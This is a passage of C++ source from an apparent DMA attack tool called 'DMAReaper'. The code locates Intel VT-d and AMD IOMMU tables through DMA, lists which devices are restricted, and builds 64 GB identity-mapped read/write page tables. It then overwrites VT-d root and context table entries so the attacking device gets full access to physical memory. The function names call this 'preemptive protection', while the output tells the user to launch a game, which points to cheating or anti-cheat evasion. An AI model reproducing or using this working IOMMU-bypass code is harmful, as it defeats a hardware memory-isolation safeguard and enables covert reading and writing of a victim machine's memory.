    Print("  Found %d PROTECTED devices:\n", protectedDevices);
    Print("============================================================\n\n");

    Print("DeviceID  Bus:Dev.Fn  Mode  PageTableRoot\n");
    Print("----------------------------------------------------------\n");

    for (const auto& pd : protectedList) {
        Print("0x%04X    %02X:%02X.%X     %d     0x%016llX\n",
              pd.deviceId, pd.bus, pd.dev, pd.func,
              pd.pagingMode, pd.pageTableRoot);
    }
    Print("----------------------------------------------------------\n");

    for (const auto& pd : protectedList) {
        if (seenPageTableRoots.find(pd.pageTableRoot) != seenPageTableRoots.end()) {
            continue;
        }
        seenPageTableRoots.insert(pd.pageTableRoot);

        Print("\n============================================================\n");
        Print("  Page Table 0x%016llX (Mode=%d)\n", pd.pageTableRoot, pd.pagingMode);
        Print("============================================================\n");

        AnalyzeAmdPageTableRanges(pd.pageTableRoot, pd.pagingMode);
    }

    return true;
}

bool DMAReaper::AnalyzeAmdPageTableRanges(uint64_t pageTableRoot, int pagingMode) {
    if (pagingMode == 0 || pageTableRoot == 0) {
        Print("  Passthrough mode - all memory accessible\n");
        return true;
    }

    // Detect RAM size via DMA probing
    uint64_t ramGigabytes = 0;
    uint8_t probeBuf[8];
    for (uint64_t gb = 256; gb >= 1; gb--) {
        uint64_t probeAddr = (gb - 1) * 0x40000000ULL + 0x1000;
        if (ReadBytes(probeAddr, sizeof(probeBuf), probeBuf)) {
            ramGigabytes = gb;
            break;
        }
    }

    if (ramGigabytes == 0) ramGigabytes = 4;

    Print("  Target RAM: %llu GB\n", ramGigabytes);

    // Read PML4
    uint8_t pml4Data[0x1000];
    if (!ReadBytes(pageTableRoot, 0x1000, pml4Data)) {
        Print("  [-] Failed to read PML4\n");
        return false;
    }

    uint64_t* pml4Entries = (uint64_t*)pml4Data;
    if (!(pml4Entries[0] & 0x1)) {
        Print("  BLOCKED: All memory (PML4[0] not present)\n");
        return true;
    }

    uint64_t pdptAddr = pml4Entries[0] & 0x000FFFFFFFFFF000ULL;
    uint8_t pdptData[0x1000];
    if (!ReadBytes(pdptAddr, 0x1000, pdptData)) {
        Print("  [-] Failed to read PDPT\n");
        return false;
    }

    uint64_t allowedGB = 0, blockedGB = 0;
    uint64_t* pdptEntries = (uint64_t*)pdptData;
    for (uint64_t gb = 0; gb < ramGigabytes && gb < 512; gb++) {
        if (pdptEntries[gb] & 0x1) {
            allowedGB++;
        } else {
            blockedGB++;
        }
    }

    Print("  ALLOWED: %llu GB, BLOCKED: %llu GB\n", allowedGB, blockedGB);
    return true;
}

//=============================================================================
// Intel VT-d Implementation
//=============================================================================

uint64_t DMAReaper::FindIntelVtdMmioBase() {
    if (m_iommuTableAddr == 0) {
        Print("[-] No DMAR table address set\n");
        return 0;
    }

    DMAR_HEADER dmarHeader;
    if (!ReadBytes(m_iommuTableAddr, sizeof(dmarHeader), (uint8_t*)&dmarHeader)) {
        Print("[-] Failed to read DMAR header\n");
        return 0;
    }

    Print("[+] DMAR table at: 0x%016llX (Length: %u)\n", m_iommuTableAddr, dmarHeader.Header.Length);

    // Validate DMAR table length - must be larger than header to contain DRHD
    if (dmarHeader.Header.Length <= sizeof(DMAR_HEADER)) {
        Print("[-] Invalid DMAR table: Length %u is too small (need > %zu)\n",
              dmarHeader.Header.Length, sizeof(DMAR_HEADER));
        Print("[!] This may be a false positive DMAR signature. Ensure VT-d is enabled in BIOS.\n");
        return 0;
    }

    Print("[+] Host Address Width: %d bits\n", dmarHeader.HostAddressWidth + 1);

    std::vector<uint8_t> tableData(dmarHeader.Header.Length);
    if (!ReadBytes(m_iommuTableAddr, dmarHeader.Header.Length, tableData.data())) {
        Print("[-] Failed to read full DMAR table\n");
        return 0;
    }

    // Parse remapping structures - look for DRHD
    size_t offset = sizeof(DMAR_HEADER);
    while (offset + 4 <= dmarHeader.Header.Length) {
        uint16_t structType = *(uint16_t*)(tableData.data() + offset);
        uint16_t structLength = *(uint16_t*)(tableData.data() + offset + 2);

        Debug("[*] DMAR structure at offset %zu: Type=0x%04X, Length=%u\n", offset, structType, structLength);

        if (structLength == 0) break;

        // DRHD = 0x0000
        if (structType == 0x0000 && offset + sizeof(DMAR_DRHD) <= dmarHeader.Header.Length) {
            DMAR_DRHD* drhd = (DMAR_DRHD*)(tableData.data() + offset);
            Print("[+] Found DRHD: Segment=%d, Flags=0x%02X\n", drhd->Segment, drhd->Flags);
            Print("[+] Intel VT-d MMIO Base: 0x%016llX\n", drhd->RegisterBase);
            return drhd->RegisterBase;
        }

        offset += structLength;
    }

    Print("[-] No DRHD structure found in DMAR table\n");
    return 0;
}

uint64_t DMAReaper::BuildIntelIdentityPageTables(uint64_t baseAddr) {
    Print("[*] Building Intel identity-mapped page tables at 0x%016llX\n", baseAddr);

    const uint64_t PAGE_SIZE_LOCAL = 0x1000;
    const uint64_t LARGE_PAGE_SIZE = 0x200000;  // 2MB
    const int NUM_GB_TO_MAP = 64;

    // Intel VT-d PTE: R=bit0, W=bit1, SuperPage=bit7
    const uint64_t PERM_BITS = 0x3;  // R + W
    const uint64_t LARGE_PAGE_BIT = (1ULL << 7);

    uint64_t pml4Addr = baseAddr;
    uint64_t pdptAddr = baseAddr + PAGE_SIZE_LOCAL;
    uint64_t pdBaseAddr = baseAddr + (2 * PAGE_SIZE_LOCAL);

    // Build PML4
    uint8_t pml4[0x1000] = {0};
    uint64_t* pml4Entries = (uint64_t*)pml4;
    pml4Entries[0] = pdptAddr | PERM_BITS;
    if (!WriteBytes(pml4Addr, 0x1000, pml4)) {
        Print("[-] Failed to write PML4\n");
        return 0;
    }

    // Build PDPT
    uint8_t pdpt[0x1000] = {0};
    uint64_t* pdptEntries = (uint64_t*)pdpt;
    for (int i = 0; i < NUM_GB_TO_MAP; i++) {
        pdptEntries[i] = (pdBaseAddr + (i * PAGE_SIZE_LOCAL)) | PERM_BITS;
    }
    if (!WriteBytes(pdptAddr, 0x1000, pdpt)) {
        Print("[-] Failed to write PDPT\n");
        return 0;
    }

    // Build PD tables with 2MB large pages
    for (int pdIndex = 0; pdIndex < NUM_GB_TO_MAP; pdIndex++) {
        uint8_t pd[0x1000] = {0};
        uint64_t* pdEntries = (uint64_t*)pd;
        for (int i = 0; i < 512; i++) {
            uint64_t physAddr = ((uint64_t)pdIndex * 512 + i) * LARGE_PAGE_SIZE;
            pdEntries[i] = physAddr | PERM_BITS | LARGE_PAGE_BIT;
        }
        if (!WriteBytes(pdBaseAddr + (pdIndex * PAGE_SIZE_LOCAL), 0x1000, pd)) {
            Print("[-] Failed to write PD[%d]\n", pdIndex);
            return 0;
        }
    }

    Print("[+] Intel page tables built: %d GB identity mapping\n", NUM_GB_TO_MAP);
    return pml4Addr;
}

bool DMAReaper::ReadRootTableEntry(uint64_t rootTableBase, uint8_t bus, INTEL_ROOT_TABLE_ENTRY& rte) {
    uint64_t rteAddr = rootTableBase + (bus * sizeof(INTEL_ROOT_TABLE_ENTRY));
    return ReadBytes(rteAddr, sizeof(INTEL_ROOT_TABLE_ENTRY), (uint8_t*)&rte);
}

bool DMAReaper::WriteRootTableEntry(uint64_t rootTableBase, uint8_t bus, const INTEL_ROOT_TABLE_ENTRY& rte) {
    uint64_t rteAddr = rootTableBase + (bus * sizeof(INTEL_ROOT_TABLE_ENTRY));
    return WriteBytes(rteAddr, sizeof(INTEL_ROOT_TABLE_ENTRY), (const uint8_t*)&rte);
}

bool DMAReaper::ReadContextTableEntry(uint64_t contextTableBase, uint8_t devfn, INTEL_CONTEXT_TABLE_ENTRY& cte) {
    uint64_t cteAddr = contextTableBase + (devfn * sizeof(INTEL_CONTEXT_TABLE_ENTRY));
    return ReadBytes(cteAddr, sizeof(INTEL_CONTEXT_TABLE_ENTRY), (uint8_t*)&cte);
}

bool DMAReaper::WriteContextTableEntry(uint64_t contextTableBase, uint8_t devfn, const INTEL_CONTEXT_TABLE_ENTRY& cte) {
    uint64_t cteAddr = contextTableBase + (devfn * sizeof(INTEL_CONTEXT_TABLE_ENTRY));
    return WriteBytes(cteAddr, sizeof(INTEL_CONTEXT_TABLE_ENTRY), (const uint8_t*)&cte);
}

bool DMAReaper::IntelPreemptiveProtect(uint64_t mmioBase, uint16_t deviceId) {
    Print("\n");
    Print("============================================================\n");
    Print("  Intel VT-d Preemptive Protection\n");
    Print("============================================================\n");
    Print("  MMIO Base: 0x%016llX\n", mmioBase);
    Print("  Device ID: 0x%04X\n", deviceId);
    Print("============================================================\n\n");

    uint8_t bus = (deviceId >> 8) & 0xFF;
    uint8_t dev = (deviceId >> 3) & 0x1F;
    uint8_t func = deviceId & 0x07;
    uint8_t devfn = (dev << 3) | func;

    Print("[*] Target: Bus %02X, Dev %02X, Func %X (devfn=0x%02X)\n\n", bus, dev, func, devfn);

    // Step 1: Get Root Table Base
    Print("[*] Step 1: Locating Root Table Base...\n");
    uint64_t rootTableBase = ReadU64(mmioBase + INTEL_VTD_MMIO::RTADDR_REG) & 0xFFFFFFFFFFFFF000ULL;
    if (rootTableBase == 0) {
        Print("[-] Failed to get Root Table Base\n");
        return false;
    }
    Print("[+] Root Table Base: 0x%016llX\n\n", rootTableBase);

    // Step 2: Read current Root Table Entry for this bus
    Print("[*] Step 2: Reading Root Table Entry for bus %02X...\n", bus);
    INTEL_ROOT_TABLE_ENTRY currentRte;
    if (!ReadRootTableEntry(rootTableBase, bus, currentRte)) {
        Print("[-] Failed to read Root Table Entry\n");
        return false;
    }

    bool rtePresent = currentRte.IsPresent();
    uint64_t contextTableBase = currentRte.GetContextTablePtr();

    Print("[+] Current RTE: Present=%s, ContextTable=0x%016llX\n\n",
          rtePresent ? "YES" : "NO", contextTableBase);

    // Step 3: Find memory for our structures
    Print("[*] Step 3: Finding memory for page tables and context table...\n");
    uint64_t tableMemory = FindUnusedPhysicalMemory();
    if (tableMemory == 0) {
        Print("[-] Failed to find unused memory\n");
        return false;
    }

    // Layout:
    //   tableMemory + 0x00000: Page Tables (PML4, PDPT, PDs) - ~264KB
    //   tableMemory + 0x50000: Context Table (4KB)
    uint64_t pageTableBase = tableMemory;
    uint64_t newContextTableBase = tableMemory + 0x50000;

    // Step 4: Build identity-mapped page tables
    Print("[*] Step 4: Building page tables...\n");
    uint64_t pageTableRoot = BuildIntelIdentityPageTables(pageTableBase);
    if (pageTableRoot == 0) {
        Print("[-] Failed to build page tables\n");
        return false;
    }
    Print("[+] Page tables at: 0x%016llX\n\n", pageTableRoot);

    // Step 5: Create/update Context Table
    Print("[*] Step 5: Creating Context Table...\n");

    uint8_t contextTable[0x1000] = {0};

    // Create Context Table Entry for our device
    INTEL_CONTEXT_TABLE_ENTRY* ctePtr = (INTEL_CONTEXT_TABLE_ENTRY*)contextTable + devfn;

    // Intel CTE format:
    //   lo[0]: Present
    //   lo[1]: Fault Processing Disable
    //   lo[3:2]: Translation Type (1 = translate all, 2 = pass-through)
    //   lo[51:12]: Second Level Page Table Pointer
    //   hi[2:0]: Address Width (AGAW) - 2 = 48-bit (4-level), 1 = 39-bit (3-level)
    //   hi[23:8]: Domain ID

    ctePtr->lo = 0x1 |                                    // Present
                 (1ULL << 2) |                            // Translation Type = 1 (translate all)
                 (pageTableRoot & 0x000FFFFFFFFFF000ULL); // Page Table Pointer
    ctePtr->hi = 0x2 |                                    // AGAW = 2 (48-bit, 4-level)
                 (1ULL << 8);                             // Domain ID = 1

    if (!WriteBytes(newContextTableBase, 0x1000, contextTable)) {
        Print("[-] Failed to write Context Table\n");
        return false;
    }
    Print("[+] Context Table at: 0x%016llX\n\n", newContextTableBase);

    // Step 6: Update Root Table Entry to point to our Context Table
    Print("[*] Step 6: Updating Root Table Entry...\n");
    INTEL_ROOT_TABLE_ENTRY newRte;
    newRte.lo = 0x1 | (newContextTableBase & 0x000FFFFFFFFFF000ULL);  // Present + Context Table Ptr
    newRte.hi = 0;

    if (!WriteRootTableEntry(rootTableBase, bus, newRte)) {
        Print("[-] Failed to write Root Table Entry\n");
        return false;
    }

    // Reinforce write
    for (int i = 0; i < 10; i++) {
        WriteRootTableEntry(rootTableBase, bus, newRte);
        Sleep(5);
    }
    Print("[+] Root Table Entry written successfully\n\n");

    // Step 7: Verify
    Print("[*] Step 7: Verifying...\n");
    INTEL_ROOT_TABLE_ENTRY verifyRte;
    if (ReadRootTableEntry(rootTableBase, bus, verifyRte)) {
        if (verifyRte.IsPresent() && verifyRte.GetContextTablePtr() == newContextTableBase) {
            Print("[+] SUCCESS: Root Table Entry configured correctly!\n");
        } else {
            Print("[!] WARNING: Root Table Entry values unexpected\n");
        }
    }

    Print("\n");
    Print("============================================================\n");
    Print("  Intel VT-d Preemptive Protection Complete\n");
    Print("  Root Table Entry: Bus %02X -> Context Table 0x%016llX\n", bus, newContextTableBase);
    Print("  Context Table Entry: devfn %02X -> Page Table 0x%016llX\n", devfn, pageTableRoot);
    Print("  Run the game NOW while protection is active!\n");
    Print("============================================================\n\n");

    return true;
}

bool DMAReaper::AnalyzeIntelPageTableRanges(uint64_t pageTableRoot, int level) {
    if (pageTableRoot == 0) {
        Print("  No page table - pass-through mode\n");
        return true;
    }

    // Read PML4 and check entries
    uint8_t pml4Data[0x1000];
    if (!ReadBytes(pageTableRoot, 0x1000, pml4Data)) {
        Print("  [-] Failed to read PML4\n");
        return false;
    }

    uint64_t* pml4Entries = (uint64_t*)pml4Data;
    if (!(pml4Entries[0] & 0x1)) {  // Intel uses bit 0 for R (present)
        Print("  BLOCKED: All memory (PML4[0] not present)\n");
        return true;
    }

    uint64_t pdptAddr = pml4Entries[0] & 0x000FFFFFFFFFF000ULL;
    uint8_t pdptData[0x1000];
    if (!ReadBytes(pdptAddr, 0x1000, pdptData)) {
        Print("  [-] Failed to read PDPT\n");
        return false;
    }

    uint64_t allowedGB = 0, blockedGB = 0;
    uint64_t* pdptEntries = (uint64_t*)pdptData;
    for (int gb = 0; gb < 64; gb++) {  // Check first 64GB
        if (pdptEntries[gb] & 0x1) {
            allowedGB++;
        } else {
            blockedGB++;
        }
    }

    Print("  ALLOWED: %llu GB, BLOCKED: %llu GB\n", allowedGB, blockedGB);
    return true;
}

bool DMAReaper::IntelScanRootTable(uint64_t rootTableBase) {
    Print("Scanning for PROTECTED devices (Intel VT-d, Bus 0-10)...\n\n");

    int protectedDevices = 0;
    std::set<uint64_t> seenPageTableRoots;

    struct ProtectedDevice {
        uint8_t bus, dev, func;
        int translationType;
        uint64_t pageTableRoot;
    };
    std::vector<ProtectedDevice> protectedList;

    // Scan buses 0-10
    for (uint8_t bus = 0; bus <= 10; bus++) {
        INTEL_ROOT_TABLE_ENTRY rte;
        if (!ReadRootTableEntry(rootTableBase, bus, rte)) {
            continue;
        }

        if (!rte.IsPresent()) continue;

        uint64_t contextTableBase = rte.GetContextTablePtr();
        if (contextTableBase == 0) continue;

        // Scan all devices on this bus (32 devices x 8 functions = 256 entries)
        for (uint8_t devfn = 0; devfn < 256; devfn++) {
            INTEL_CONTEXT_TABLE_ENTRY cte;
            if (!ReadContextTableEntry(contextTableBase, devfn, cte)) {
                continue;
            }

            if (!cte.IsPresent()) continue;

            int translationType = cte.GetTranslationType();
            uint64_t pageTableRoot = cte.GetPageTablePtr();

            // Translation Type: 0=untranslated, 1=translate all, 2=pass-through
            if (translationType == 1 && pageTableRoot != 0) {
                ProtectedDevice pd;
                pd.bus = bus;
                pd.dev = (devfn >> 3) & 0x1F;
                pd.func = devfn & 0x07;
                pd.translationType = translationType;
                pd.pageTableRoot = pageTableRoot;

                protectedList.push_back(pd);
                protectedDevices++;
            }
        }
    }

    if (protectedDevices == 0) {
        Print("[+] No protected devices found - all devices have passthrough access!\n");
        return true;
    }

    Print("============================================================\n");
    Print("  Found %d PROTECTED devices:\n", protectedDevices);
    Print("============================================================\n\n");

    Print("Bus:Dev.Fn  TransType  PageTableRoot\n");
    Print("----------------------------------------------------------\n");

    for (const auto& pd : protectedList) {
        const char* transTypeStr = (pd.translationType == 1) ? "Translate" :
                                   (pd.translationType == 2) ? "PassThru" : "Unknown";
        Print("%02X:%02X.%X     %-9s  0x%016llX\n",
              pd.bus, pd.dev, pd.func,
              transTypeStr, pd.pageTableRoot);
    }
    Print("----------------------------------------------------------\n");

    // Analyze unique page table roots
    for (const auto& pd : protectedList) {
        if (seenPageTableRoots.find(pd.pageTableRoot) != seenPageTableRoots.end()) {
            continue;
        }
        seenPageTableRoots.insert(pd.pageTableRoot);

        Print("\n============================================================\n");
        Print("  Page Table 0x%016llX\n", pd.pageTableRoot);
        Print("============================================================\n");

        AnalyzeIntelPageTableRanges(pd.pageTableRoot, 4);
    }

    return true;
}
